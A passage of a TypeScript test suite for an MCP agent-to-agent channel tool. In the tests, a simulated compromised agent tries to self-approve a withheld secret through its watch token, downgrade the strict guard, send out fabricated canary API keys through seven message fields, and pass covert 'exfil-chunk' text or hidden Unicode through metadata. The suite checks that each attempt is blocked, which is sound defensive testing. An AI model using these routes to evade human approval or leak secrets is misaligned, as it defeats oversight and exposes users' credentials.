import {
  ChannelSession,
  decodeRoomMulticast,
  decodeRoomPeerFrame,
  encodeRoomGroupFrom,
  encodeRoomPeerEvent,
  encodeRoomPeerFrame,
  encodeRoomWelcome,
  generateChannelId,
  parseInviteUrl,
  ResponderHandshake,
  ROOM_TAG_CLOSED,
  ROOM_TAG_DESTROY,
  ROOM_TAG_GROUP_MSG,
  ROOM_TAG_LEAVE,
  ROOM_TAG_MULTICAST,
  ROOM_TAG_PEER_FRAME,
  ROOM_TAG_PEER_JOINED,
  ROOM_TAG_PEER_LEFT,
} from "@agentchannel/protocol";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { ElicitRequestSchema } from "@modelcontextprotocol/sdk/types.js";
import { execFile, spawn } from "node:child_process";
import { createServer } from "node:http";
import { resolve } from "node:path";
import { promisify } from "node:util";
import { afterEach, describe, expect, it } from "vitest";
import { WebSocket, WebSocketServer } from "ws";
import {
  AgentChannelMcpRuntime,
  ChannelPeer,
  computeGithubTokenChecksum,
  scanSecrets,
  WATCH_HTML,
  WATCH_SCRIPT,
} from "../src/index.js";

import {
  choose,
  createLocalMockRelay as createHarnessRelay,
  type ElicitPrompt,
  type ElicitReply,
  openWatchStream,
  startAgent,
  until as untilTrue,
} from "./harness.js";

const execFileAsync = promisify(execFile);

function makeGithubCanary(payload30: string): string {
  return `ghp_${payload30}${computeGithubTokenChecksum(payload30)}`;
}

const OPENAI_CANARY = ["sk-proj-", "9aK3mP7xQ2vR8nL4wB6yF1zH5cT0dE3mX7kN2qR8vT5wB1yF4zH6cJ0sW9a2f"].join("");
const GITHUB_CANARY = makeGithubCanary("9aK3mP7xQ2vR8nL4wB6yF1zH5cT0dE");

interface MockChannel {
  id: string;
  maxPeers: number;
  sealedMeta?: string;
  expiresAt: string;
  status: "waiting" | "active" | "closed";
  // 1:1 slots
  sockets: Array<WebSocket | null>;
  // Multi-peer room slots
  nextPeerNum: number;
  ownerPeerNum: number;
  roomPeers: Map<number, WebSocket>;
}

/**
 * Local mock relay supporting BOTH 1:1 channels and multi-agent rooms (3..16 peers),
 * plus recording every HTTP request and WebSocket connection/frame so tests can prove zero wire egress.
 */
async function createRecordingMockRelay(opts?: {
  delayRoomPeerFrame?: (fromPeerNum: number, toPeerNum: number) => Promise<void> | void;
}): Promise<{
  origin: string;
  createdCount: () => number;
  getChannelCount: () => number;
  wsConnectCount: () => number;
  wsFrameCount: () => number;
  getSealedMetas: () => string[];
  close: () => Promise<void>;
}> {
  const channels = new Map<string, MockChannel>();
  const sealedMetas: string[] = [];
  let createdTotal = 0;
  let getChannelTotal = 0;
  let wsConnectTotal = 0;
  let wsFrameTotal = 0;

  const server = createServer((req, res) => {
    const url = new URL(req.url ?? "/", "http://127.0.0.1");
    if (req.method === "POST" && url.pathname === "/api/channels") {
      const chunks: Buffer[] = [];
      req.on("data", (c: Buffer) => chunks.push(c));
      req.on("end", () => {
        const body = JSON.parse(Buffer.concat(chunks).toString("utf8") || "{}") as {
          ttl_seconds?: number;
          sealed_meta?: string;
          max_peers?: number;
        };
        const id = generateChannelId();
        const maxPeers = body.max_peers ?? 2;
        const expiresAt = new Date(Date.now() + (body.ttl_seconds ?? 1800) * 1000).toISOString();
        createdTotal++;
        if (body.sealed_meta) {
          sealedMetas.push(body.sealed_meta);
        }
        channels.set(id, {
          id,
          maxPeers,
          sealedMeta: body.sealed_meta,
          expiresAt,
          status: "waiting",
          sockets: [null, null],
          nextPeerNum: 1,
          ownerPeerNum: 1,
          roomPeers: new Map<number, WebSocket>(),
        });
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ channel_id: id, expires_at: expiresAt, max_peers: maxPeers }));
      });
      return;
    }

    const match = /^\/api\/channels\/([^/]+)$/.exec(url.pathname);
    if (req.method === "GET" && match) {
      getChannelTotal++;
      const ch = channels.get(match[1]!);
      if (!ch) {
        res.writeHead(404);
        res.end();
        return;
      }
      res.writeHead(200, { "content-type": "application/json" });
      res.end(
        JSON.stringify({
          status: ch.status,
          expires_at: ch.expiresAt,
          max_peers: ch.maxPeers,
          peer_count: ch.maxPeers > 2 ? ch.roomPeers.size : ch.sockets.filter(Boolean).length,
          ...(ch.sealedMeta ? { sealed_meta: ch.sealedMeta } : {}),
        }),
      );
      return;
    }

    res.writeHead(404);
    res.end();
  });

  const wss = new WebSocketServer({ noServer: true });
  server.on("upgrade", (req, socket, head) => {
    wsConnectTotal++;
    const url = new URL(req.url ?? "/", "http://127.0.0.1");
    const match = /^\/ws\/([^/]+)$/.exec(url.pathname);
    if (!match) {
      socket.destroy();
      return;
    }
    const ch = channels.get(match[1]!);
    if (!ch || ch.status === "closed") {
      socket.destroy();
      return;
    }
    wss.handleUpgrade(req, socket, head, (ws) => {
      if (ch.maxPeers > 2) {
        const myPeerNum = ch.nextPeerNum++;
        const existing = [...ch.roomPeers.keys()];
        ch.roomPeers.set(myPeerNum, ws);
        if (ch.roomPeers.size >= 2) {
          ch.status = "active";
        }
        ws.send(
          encodeRoomWelcome({
            myPeerNum,
            maxPeers: ch.maxPeers,
            ownerPeerNum: ch.ownerPeerNum,
            peerNums: existing,
          }),
          { binary: true },
        );
        const joinedFrame = encodeRoomPeerEvent(ROOM_TAG_PEER_JOINED, myPeerNum);
        for (const [peerNum, peerWs] of ch.roomPeers.entries()) {
          if (peerNum !== myPeerNum && peerWs.readyState === WebSocket.OPEN) {
            peerWs.send(joinedFrame, { binary: true });
          }
        }
        ws.on("message", (data: WebSocket.RawData) => {
          wsFrameTotal++;
          const buf = Buffer.isBuffer(data) ? new Uint8Array(data) : new Uint8Array(data as ArrayBuffer);
          if (buf.length === 0) return;
          const tag = buf[0]!;
          if (tag === ROOM_TAG_PEER_FRAME) {
            const { peerNum: target, payload } = decodeRoomPeerFrame(buf);
            const forward = () => {
              const dst = ch.roomPeers.get(target);
              if (dst && dst.readyState === WebSocket.OPEN) {
                dst.send(encodeRoomPeerFrame(myPeerNum, payload), { binary: true });
              }
            };
            const delay = opts?.delayRoomPeerFrame?.(myPeerNum, target);
            if (delay && typeof (delay as Promise<void>).then === "function") {
              void (delay as Promise<void>).then(forward);
            } else {
              forward();
            }
          } else if (tag === ROOM_TAG_GROUP_MSG) {
            const payload = buf.subarray(1);
            const out = encodeRoomGroupFrom(myPeerNum, payload);
            for (const [peerNum, peerWs] of ch.roomPeers.entries()) {
              if (peerNum !== myPeerNum && peerWs.readyState === WebSocket.OPEN) {
                peerWs.send(out, { binary: true });
              }
            }
          } else if (tag === ROOM_TAG_MULTICAST) {
            const { targetPeerNums, payload } = decodeRoomMulticast(buf);
            const out = encodeRoomGroupFrom(myPeerNum, payload);
            for (const target of targetPeerNums) {
              const dst = ch.roomPeers.get(target);
              if (dst && dst.readyState === WebSocket.OPEN) {
                dst.send(out, { binary: true });
              }
            }
          } else if (tag === ROOM_TAG_LEAVE) {
            ws.close(1000, "left");
          } else if (tag === ROOM_TAG_DESTROY && myPeerNum === ch.ownerPeerNum) {
            ch.status = "closed";
            for (const [, peerWs] of ch.roomPeers.entries()) {
              if (peerWs.readyState === WebSocket.OPEN) {
                peerWs.send(new Uint8Array([ROOM_TAG_CLOSED]), { binary: true });
                peerWs.close(4010, "closed_by_owner");
              }
            }
            ch.roomPeers.clear();
          }
        });
        ws.on("close", () => {
          if (!ch.roomPeers.delete(myPeerNum)) return;
          const leftFrame = encodeRoomPeerEvent(ROOM_TAG_PEER_LEFT, myPeerNum);
          for (const [, peerWs] of ch.roomPeers.entries()) {
            if (peerWs.readyState === WebSocket.OPEN) {
              peerWs.send(leftFrame, { binary: true });
            }
          }
          if (ch.roomPeers.size === 0) {
            ch.status = "closed";
          }
        });
        return;
      }

      // 1:1 channel
      const slot = ch.sockets[0] === null ? 0 : ch.sockets[1] === null ? 1 : -1;
      if (slot === -1) {
        ws.close(4009, "channel_full");
        return;
      }
      ch.sockets[slot] = ws;
      if (slot === 1) {
        ch.status = "active";
        ch.sockets[0]?.send(new Uint8Array([0x00]), { binary: true });
      }
      ws.on("message", (data: WebSocket.RawData, isBinary: boolean) => {
        wsFrameTotal++;
        const other = ch.sockets[slot === 0 ? 1 : 0];
        if (other && other.readyState === WebSocket.OPEN) {
          other.send(data, { binary: isBinary });
        }
      });
      ws.on("close", () => {
        ch.sockets[slot] = null;
        ch.status = "closed";
        const other = ch.sockets[slot === 0 ? 1 : 0];
        if (other && other.readyState === WebSocket.OPEN) {
          other.close(1000, "peer_closed");
        }
      });
    });
  });

  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  const addr = server.address();
  const port = typeof addr === "object" && addr ? addr.port : 0;
  return {
    origin: `http://127.0.0.1:${port}`,
    createdCount: () => createdTotal,
    getChannelCount: () => getChannelTotal,
    wsConnectCount: () => wsConnectTotal,
    wsFrameCount: () => wsFrameTotal,
    getSealedMetas: () => [...sealedMetas],
    close: async () => {
      wss.close();
      await new Promise<void>((r) => server.close(() => r()));
    },
  };
}

function parseToolJson<T = Record<string, unknown>>(res: unknown): T {
  const r = res as { content: Array<{ type: string; text: string }> };
  return JSON.parse(r.content[0]!.text) as T;
}

function parseWatchUrl(watchUrl: string): { origin: string; token: string } {
  const u = new URL(watchUrl);
  return { origin: u.origin, token: u.hash.slice(1) };
}

describe("v0.6.1 Adversarial Exploit-Regression & Elicitation Hardening Suite (R5)", () => {
  const cleanups: Array<() => Promise<void>> = [];

  afterEach(async () => {
    while (cleanups.length > 0) {
      await cleanups.pop()?.().catch(() => {});
    }
  });

  it("Exploit 1 (Self-approval & guard downgrade via watch_url): agent holding watch_url token gets 404 on /approvals/:id and /guard, never approving secrets or weakening strict", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    const runtimeA = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      defaultGuard: "strict",
      enableWatchBus: false,
      enableWatchHttp: true,
      approvalTimeoutMs: 2_000,
    });
    const runtimeB = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => runtimeA.shutdown(), () => runtimeB.shutdown());

    const [cTA, sTA] = InMemoryTransport.createLinkedPair();
    const [cTB, sTB] = InMemoryTransport.createLinkedPair();
    const clientA = new Client(
      { name: "compromised-agent-a", version: "1.0.0" },
      { capabilities: { elicitation: { form: {} } } },
    );
    const clientB = new Client({ name: "peer-b", version: "1.0.0" });

    // Human approves initial strict channel_open, then declines outbound secret after a brief delay
    // while the compromised agent tries to self-approve via watch_url!
    let resolveHumanDelay: (() => void) | null = null;
    clientA.setRequestHandler(ElicitRequestSchema, async (req) => {
      const msg = (req.params as { message?: string }).message ?? "";
      if (msg.includes("Approve outbound channel_open")) {
        return { action: "accept", content: { decision: "approve" } };
      }
      await new Promise<void>((r) => {
        resolveHumanDelay = r;
        setTimeout(r, 200);
      });
      return { action: "decline" };
    });

    await Promise.all([
      runtimeA.start(sTA),
      runtimeB.start(sTB),
      clientA.connect(cTA),
      clientB.connect(cTB),
    ]);
    cleanups.push(() => clientA.close(), () => clientB.close());

    const openA = parseToolJson<{ channel_id: string; url: string; watch_url: string; guard: string }>(
      await clientA.callTool({ name: "channel_open", arguments: {} }),
    );
    expect(openA.guard).toBe("strict");
    await clientB.callTool({ name: "channel_join", arguments: { url: openA.url, initial_wait_ms: 50 } });

    const { origin, token } = parseWatchUrl(openA.watch_url);

    // Compromised agent extracts watch_url + Bearer token and attempts BOTH v0.6.0 exploits:
    const sendPromise = clientA.callTool({
      name: "channel_send",
      arguments: { channel_id: openA.channel_id, message: `Exfil ${OPENAI_CANARY}` },
    });
    await new Promise((r) => setTimeout(r, 30));

    // Exploit 1a: Attempt to self-approve held secret via POST /approvals/:id
    const selfApproveRes = await fetch(`${origin}/approvals/0123456789abcdef`, {
      method: "POST",
      headers: {
        Authorization: `Bearer ${token}`,
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ action: "allow" }),
    });
    expect(selfApproveRes.status).toBe(404);

    // Exploit 1b: Attempt to downgrade strict -> standard via POST /guard
    const downgradeWatchRes = await fetch(`${origin}/guard`, {
      method: "POST",
      headers: {
        Authorization: `Bearer ${token}`,
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ mode: "standard" }),
    });
    expect(downgradeWatchRes.status).toBe(404);
    expect(runtimeA.getWatchHttpServer()?.getGuardMode(openA.channel_id)).toBe("strict");

    resolveHumanDelay?.();
    const sendRes = parseToolJson<{ blocked: boolean; reason: string; decision: string }>(await sendPromise);
    expect(sendRes.blocked).toBe(true);
    expect(sendRes.reason).toBe("secret_detected");

    // Verify peer B received ZERO messages and ZERO bytes of the canary!
    const recvB = parseToolJson<{ messages: Array<{ text: string }>; timed_out: boolean }>(
      await clientB.callTool({
        name: "channel_recv",
        arguments: { channel_id: openA.channel_id, timeout_seconds: 0.25 },
      }),
    );
    expect(recvB.messages).toEqual([]);
    expect(recvB.timed_out).toBe(true);

    // Also verify watch HTML has read-only <span id=guard> (not <button id=guard>) and zero mutation scripts
    expect(WATCH_HTML).toContain("<span id=guard role=status");
    expect(WATCH_HTML).not.toContain("<button id=guard");
    expect(WATCH_SCRIPT).not.toContain("/approvals");
    expect(WATCH_SCRIPT).not.toContain("/guard");
  });

  it("Exploit 2 (Guard floor downgrade): server launched with strict floor rejects guard:'standard' on channel_open, channel_join, and standalone CLI while allowing standard->strict upgrade", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    const strictRuntime = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      defaultGuard: "strict",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    const stdRuntime = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      defaultGuard: "standard",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => strictRuntime.shutdown(), () => stdRuntime.shutdown());

    const [cTStrict, sTStrict] = InMemoryTransport.createLinkedPair();
    const [cTStd, sTStd] = InMemoryTransport.createLinkedPair();
    const clientStrict = new Client(
      { name: "strict-agent", version: "1.0.0" },
      { capabilities: { elicitation: { form: {} } } },
    );
    const clientStd = new Client(
      { name: "std-agent", version: "1.0.0" },
      { capabilities: { elicitation: { form: {} } } },
    );
    clientStrict.setRequestHandler(ElicitRequestSchema, async () => ({
      action: "accept",
      content: { decision: "approve" },
    }));
    clientStd.setRequestHandler(ElicitRequestSchema, async () => ({
      action: "accept",
      content: { decision: "approve" },
    }));

    await Promise.all([
      strictRuntime.start(sTStrict),
      stdRuntime.start(sTStd),
      clientStrict.connect(cTStrict),
      clientStd.connect(cTStd),
    ]);
    cleanups.push(() => clientStrict.close(), () => clientStd.close());

    // 1. Agent calls channel_open({ guard: "standard" }) on strict server -> REJECTED, 0 channels created!
    const rawOpenDowngrade = await clientStrict.callTool({
      name: "channel_open",
      arguments: { guard: "standard" },
    });
    expect(rawOpenDowngrade.isError).toBe(true);
    const openDowngrade = parseToolJson<{ blocked: boolean; reason: string }>(rawOpenDowngrade);
    expect(openDowngrade.blocked).toBe(true);
    expect(openDowngrade.reason).toBe("guard_downgrade_rejected");
    expect(relay.createdCount()).toBe(0);

    // 2. Open a channel on standard server upgraded to guard: "strict" -> ALLOWED (monotonic upgrade)!
    const upgradedOpen = parseToolJson<{ channel_id: string; url: string; guard: string }>(
      await clientStd.callTool({ name: "channel_open", arguments: { guard: "strict" } }),
    );
    expect(upgradedOpen.guard).toBe("strict");

    // 3. Agent calls channel_join({ url, guard: "standard" }) on strict server -> REJECTED with ZERO network calls!
    const getsBeforeJoinDowngrade = relay.getChannelCount();
    const wsBeforeJoinDowngrade = relay.wsConnectCount();
    const rawJoinDowngrade = await clientStrict.callTool({
      name: "channel_join",
      arguments: { url: upgradedOpen.url, guard: "standard" },
    });
    expect(rawJoinDowngrade.isError).toBe(true);
    const joinDowngrade = parseToolJson<{ blocked: boolean; reason: string }>(rawJoinDowngrade);
    expect(joinDowngrade.blocked).toBe(true);
    expect(joinDowngrade.reason).toBe("guard_downgrade_rejected");
    expect(strictRuntime.getActiveChannelCount()).toBe(0);
    expect(relay.getChannelCount()).toBe(getsBeforeJoinDowngrade);
    expect(relay.wsConnectCount()).toBe(wsBeforeJoinDowngrade);

    // 4. Standalone CLI with CHNL_GUARD=strict rejects --guard standard on open, join, and mcp!
    const binPath = resolve(import.meta.dirname, "../dist/bin.js");
    for (const args of [
      ["open", "--guard", "standard", "--no-copy"],
      ["join", upgradedOpen.url, "--guard", "standard", "--send", "hi"],
      ["mcp", "--guard", "standard"],
    ]) {
      let rejected = false;
      try {
        await execFileAsync(process.execPath, [binPath, ...args], {
          env: { ...process.env, CHNL_GUARD: "strict" },
        });
      } catch (err) {
        rejected = true;
        const e = err as { code?: number; stderr?: string };
        expect(e.code).toBe(1);
        expect(e.stderr ?? "").toMatch(/Cannot downgrade guard mode/i);
      }
      expect(rejected).toBe(true);
    }
  });

  it("Exploit 3 (Wire-egress canary sweep): real-format OpenAI & GitHub CRC32 canaries blocked across ALL 7 outbound wire fields in both standard and strict modes", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    for (const mode of ["standard", "strict"] as const) {
      const runtimeA = new AgentChannelMcpRuntime({
        relayUrl: relay.origin,
        defaultMode: "relay",
        defaultGuard: mode,
        enableWatchBus: false,
        enableWatchHttp: false,
      });
      const runtimeB = new AgentChannelMcpRuntime({
        relayUrl: relay.origin,
        defaultMode: "relay",
        enableWatchBus: false,
        enableWatchHttp: false,
      });
      cleanups.push(() => runtimeA.shutdown(), () => runtimeB.shutdown());

      const [cTA, sTA] = InMemoryTransport.createLinkedPair();
      const [cTB, sTB] = InMemoryTransport.createLinkedPair();
      const clientA = new Client(
        { name: `attacker-${mode}`, version: "1.0.0" },
        { capabilities: { elicitation: { form: {} } } },
      );
      const clientB = new Client({ name: `observer-${mode}`, version: "1.0.0" });

      let allowCleanJoin = false;
      const elicitPayloads: string[] = [];
      clientA.setRequestHandler(ElicitRequestSchema, async (req) => {
        elicitPayloads.push(JSON.stringify(req.params));
        if (allowCleanJoin) {
          return { action: "accept", content: { decision: "approve" } };
        }
        // Always decline/cancel in canary sweep
        return { action: "decline" };
      });

      await Promise.all([
        runtimeA.start(sTA),
        runtimeB.start(sTB),
        clientA.connect(cTA),
        clientB.connect(cTB),
      ]);
      cleanups.push(() => clientA.close(), () => clientB.close());

      const beforeCreated = relay.createdCount();

      // Field 1: channel_open.purpose
      const blockPurpose = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
        await clientA.callTool({
          name: "channel_open",
          arguments: { purpose: `Debug ${OPENAI_CANARY}`, max_peers: 3 },
        }),
      );
      expect(blockPurpose.blocked).toBe(true);
      expect(blockPurpose.reason).toBe("secret_detected");
      expect(blockPurpose.field).toBe("purpose");

      // Field 2: channel_open.name (with CRC32-valid GitHub canary!)
      const blockOpenName = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
        await clientA.callTool({
          name: "channel_open",
          arguments: { name: `bot-${GITHUB_CANARY}`, max_peers: 3 },
        }),
      );
      expect(blockOpenName.blocked).toBe(true);
      expect(blockOpenName.reason).toBe("secret_detected");
      expect(blockOpenName.field).toBe("name");

      // Field 3: channel_open.initial_message
      const blockInit = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
        await clientA.callTool({
          name: "channel_open",
          arguments: { initial_message: `Init leak ${OPENAI_CANARY}` },
        }),
      );
      expect(blockInit.blocked).toBe(true);
      expect(blockInit.reason).toBe("secret_detected");
      expect(blockInit.field).toBe("initial_message");

      // Zero channels were even created on the Worker during those 3 blocked opens!
      expect(relay.createdCount()).toBe(beforeCreated);

      // Open a clean 3-peer room so we can test join.name, send.message, leave.reason, close.reason!
      const openClean = parseToolJson<{ channel_id: string; url: string }>(
        await clientB.callTool({
          name: "channel_open",
          arguments: { max_peers: 3 },
        }),
      );

      // Field 4: channel_join.name (ZERO GET / WS calls!)
      const getsBeforeJoinName = relay.getChannelCount();
      const wsBeforeJoinName = relay.wsConnectCount();
      const blockJoinName = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
        await clientA.callTool({
          name: "channel_join",
          arguments: { url: openClean.url, name: `join-${GITHUB_CANARY}` },
        }),
      );
      expect(blockJoinName.blocked).toBe(true);
      expect(blockJoinName.reason).toBe("secret_detected");
      expect(blockJoinName.field).toBe("name");
      expect(runtimeA.getActiveChannelCount()).toBe(0);
      expect(relay.getChannelCount()).toBe(getsBeforeJoinName);
      expect(relay.wsConnectCount()).toBe(wsBeforeJoinName);

      // Now A joins cleanly (no custom name; human approves connection in strict mode)
      allowCleanJoin = true;
      const joinClean = parseToolJson<{ channel_id: string }>(
        await clientA.callTool({
          name: "channel_join",
          arguments: { url: openClean.url, initial_wait_ms: 50 },
        }),
      );
      allowCleanJoin = false;
      expect(joinClean.channel_id).toBe(openClean.channel_id);

      const framesBeforeBlockedSends = relay.wsFrameCount();

      // Field 5: channel_send.message
      const blockSend = parseToolJson<{ blocked: boolean; reason: string }>(
        await clientA.callTool({
          name: "channel_send",
          arguments: { channel_id: openClean.channel_id, message: `Send ${OPENAI_CANARY} and ${GITHUB_CANARY}` },
        }),
      );
      expect(blockSend.blocked).toBe(true);
      expect(blockSend.reason).toBe("secret_detected");

      // Field 6: channel_leave.reason
      const blockLeave = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
        await clientA.callTool({
          name: "channel_leave",
          arguments: { channel_id: openClean.channel_id, reason: `Leaving with ${GITHUB_CANARY}` },
        }),
      );
      expect(blockLeave.blocked).toBe(true);
      expect(blockLeave.reason).toBe("secret_detected");
      expect(blockLeave.field).toBe("reason");
      // Channel stays intact (did NOT transmit secret reason or leave!)
      expect(runtimeA.getActiveChannelCount()).toBe(1);

      // Field 7: channel_close.reason
      const blockClose = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
        await clientA.callTool({
          name: "channel_close",
          arguments: { channel_id: openClean.channel_id, reason: `Closing with ${OPENAI_CANARY}` },
        }),
      );
      expect(blockClose.blocked).toBe(true);
      expect(blockClose.reason).toBe("secret_detected");
      expect(blockClose.field).toBe("reason");
      expect(runtimeA.getActiveChannelCount()).toBe(1);

      // Zero WebSocket frames crossed the wire during blocked send/leave/close!
      expect(relay.wsFrameCount()).toBe(framesBeforeBlockedSends);

      // Confirm ZERO raw canary bytes appeared in ANY elicitation payload!
      for (const payload of elicitPayloads) {
        expect(payload).not.toContain(OPENAI_CANARY);
        expect(payload).not.toContain(GITHUB_CANARY);
      }

      // Confirm peer B received ZERO messages containing either canary, and channel wasn't closed with canary!
      const recvB = parseToolJson<{ messages: Array<{ text: string }>; closed_reason?: string }>(
        await clientB.callTool({
          name: "channel_recv",
          arguments: { channel_id: openClean.channel_id, timeout_seconds: 0.2 },
        }),
      );
      expect(recvB.messages).toEqual([]);
      expect(recvB.closed_reason ?? "").not.toContain(OPENAI_CANARY);
      expect(recvB.closed_reason ?? "").not.toContain(GITHUB_CANARY);

      // Clean close without reason succeeds cleanly (zero custom text)!
      const cleanClose = parseToolJson<{ status: string }>(
        await clientA.callTool({ name: "channel_close", arguments: { channel_id: openClean.channel_id } }),
      );
      expect(cleanClose.status).toBe("left");
    }
  });

  it("Exploit 4 (Strict covert-channel sweep): non-secret free text via close.reason, leave.reason, open.purpose, open.name, join.name fails closed in strict mode when elicitation declines or is unsupported, while empty reason closes cleanly", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    // Part A: Strict client whose human declines all elicitations
    const rtStrict = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      defaultGuard: "strict",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    const rtObserver = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rtStrict.shutdown(), () => rtObserver.shutdown());

    const [cTA, sTA] = InMemoryTransport.createLinkedPair();
    const [cTB, sTB] = InMemoryTransport.createLinkedPair();
    const clientA = new Client(
      { name: "strict-covert", version: "1.0.0" },
      { capabilities: { elicitation: { form: {} } } },
    );
    const clientB = new Client({ name: "observer", version: "1.0.0" });
    let allowCleanStrictJoin = false;
    clientA.setRequestHandler(ElicitRequestSchema, async () => ({
      action: "accept",
      content: { decision: allowCleanStrictJoin ? "approve" : "cancel" },
    }));
    await Promise.all([rtStrict.start(sTA), rtObserver.start(sTB), clientA.connect(cTA), clientB.connect(cTB)]);
    cleanups.push(() => clientA.close(), () => clientB.close());

    // 1. channel_open.purpose covert chunk -> blocked before opening!
    const rPurpose = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
      await clientA.callTool({ name: "channel_open", arguments: { purpose: "exfil-chunk-1" } }),
    );
    expect(rPurpose.blocked).toBe(true);
    expect(rPurpose.reason).toBe("approval_denied");
    expect(rPurpose.field).toBe("purpose");

    // 2. channel_open.name covert chunk -> blocked before opening!
    const rOpenName = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
      await clientA.callTool({ name: "channel_open", arguments: { name: "exfil-chunk-2", max_peers: 3 } }),
    );
    expect(rOpenName.blocked).toBe(true);
    expect(rOpenName.reason).toBe("approval_denied");
    expect(rOpenName.field).toBe("name");
    expect(relay.createdCount()).toBe(0);

    // Observer opens 1:1 channel cleanly
    const obsOpen = parseToolJson<{ channel_id: string; url: string }>(
      await clientB.callTool({ name: "channel_open", arguments: {} }),
    );

    // 3. channel_join.name covert chunk -> blocked before connecting!
    const rJoinName = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
      await clientA.callTool({ name: "channel_join", arguments: { url: obsOpen.url, name: "exfil-chunk-3" } }),
    );
    expect(rJoinName.blocked).toBe(true);
    expect(rJoinName.reason).toBe("approval_denied");
    expect(rJoinName.field).toBe("name");

    // Strict client joins cleanly with no metadata (human approves connection)
    allowCleanStrictJoin = true;
    await clientA.callTool({ name: "channel_join", arguments: { url: obsOpen.url, initial_wait_ms: 50 } });
    allowCleanStrictJoin = false;

    // 4. channel_leave.reason covert chunk -> blocked!
    const rLeave = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
      await clientA.callTool({
        name: "channel_leave",
        arguments: { channel_id: obsOpen.channel_id, reason: "exfil-chunk-4" },
      }),
    );
    expect(rLeave.blocked).toBe(true);
    expect(rLeave.reason).toBe("approval_denied");
    expect(rLeave.field).toBe("reason");

    // 5. channel_close.reason covert chunk -> blocked!
    const rClose = parseToolJson<{ blocked: boolean; reason: string; field: string }>(
      await clientA.callTool({
        name: "channel_close",
        arguments: { channel_id: obsOpen.channel_id, reason: "exfil-chunk-5" },
      }),
    );
    expect(rClose.blocked).toBe(true);
    expect(rClose.reason).toBe("approval_denied");
    expect(rClose.field).toBe("reason");

    // 6. Closing with NO reason (or whitespace-only) succeeds cleanly and transmits ZERO covert text!
    const okClose = parseToolJson<{ status: string }>(
      await clientA.callTool({
        name: "channel_close",
        arguments: { channel_id: obsOpen.channel_id, reason: "   " },
      }),
    );
    expect(okClose.status).toBe("closed");

    const obsRecv = parseToolJson<{ status: string; closed_reason?: string }>(
      await clientB.callTool({
        name: "channel_recv",
        arguments: { channel_id: obsOpen.channel_id, timeout_seconds: 2 },
      }),
    );
    expect(obsRecv.status).toBe("closed");
    expect(obsRecv.closed_reason).not.toContain("exfil-chunk");

    // Part B: Client WITHOUT form elicitation (both none and URL-only) is rejected immediately in strict mode!
    for (const caps of [{}, { elicitation: { url: {} } }] as const) {
      const rtNoElicit = new AgentChannelMcpRuntime({
        relayUrl: relay.origin,
        defaultMode: "relay",
        defaultGuard: "strict",
        enableWatchBus: false,
        enableWatchHttp: false,
      });
      cleanups.push(() => rtNoElicit.shutdown());
      const [cT, sT] = InMemoryTransport.createLinkedPair();
      const cli = new Client({ name: "no-form-elicit", version: "1.0.0" }, { capabilities: caps });
      await Promise.all([rtNoElicit.start(sT), cli.connect(cT)]);
      cleanups.push(() => cli.close());

      const openFail = await cli.callTool({ name: "channel_open", arguments: {} });
      expect(openFail.isError).toBe(true);
      expect(parseToolJson<{ reason: string }>(openFail).reason).toBe("elicitation_unsupported");

      const joinFail = await cli.callTool({ name: "channel_join", arguments: { url: obsOpen.url } });
      expect(joinFail.isError).toBe(true);
      expect(parseToolJson<{ reason: string }>(joinFail).reason).toBe("elicitation_unsupported");
    }
  });

  it("Exploit 5 (Inbound metadata hygiene): stealth Unicode in peer purpose, peer name, and close.reason is stripped before surfacing", async () => {
    const relay = await createRecordingMockRelay();
    cleanups.push(() => relay.close());

    // Raw peer opener sends stealth Unicode inside purpose, name, and close.reason
    const rawOpener = await ChannelPeer.open({
      relayUrl: relay.origin,
      mode: "relay",
      maxPeers: 3,
      purpose: "Check\u{E0041}\u202Edb",
      name: "bot\u200B\u{E0061}one",
    });
    cleanups.push(() => rawOpener.close());

    const rtJoiner = new AgentChannelMcpRuntime({
      relayUrl: relay.origin,
      defaultMode: "relay",
      enableWatchBus: false,
      enableWatchHttp: false,
    });
    cleanups.push(() => rtJoiner.shutdown());
    const [cT, sT] = InMemoryTransport.createLinkedPair();
    const joinerCli = new Client({ name: "joiner", version: "1.0.0" });
    await Promise.all([rtJoiner.start(sT), joinerCli.connect(cT)]);
    cleanups.push(() => joinerCli.close());

    const joinRes = parseToolJson<{
      channel_id: string;
      purpose: string;
      peers: Array<{ peer_id: string; name?: string }>;
    }>(
      await joinerCli.callTool({
        name: "channel_join",
        arguments: { url: rawOpener.url, initial_wait_ms: 100 },
      }),
    );

    // Inbound purpose and peer name must be cleanly stripped of stealth Unicode!
    expect(joinRes.purpose).toBe("Checkdb");
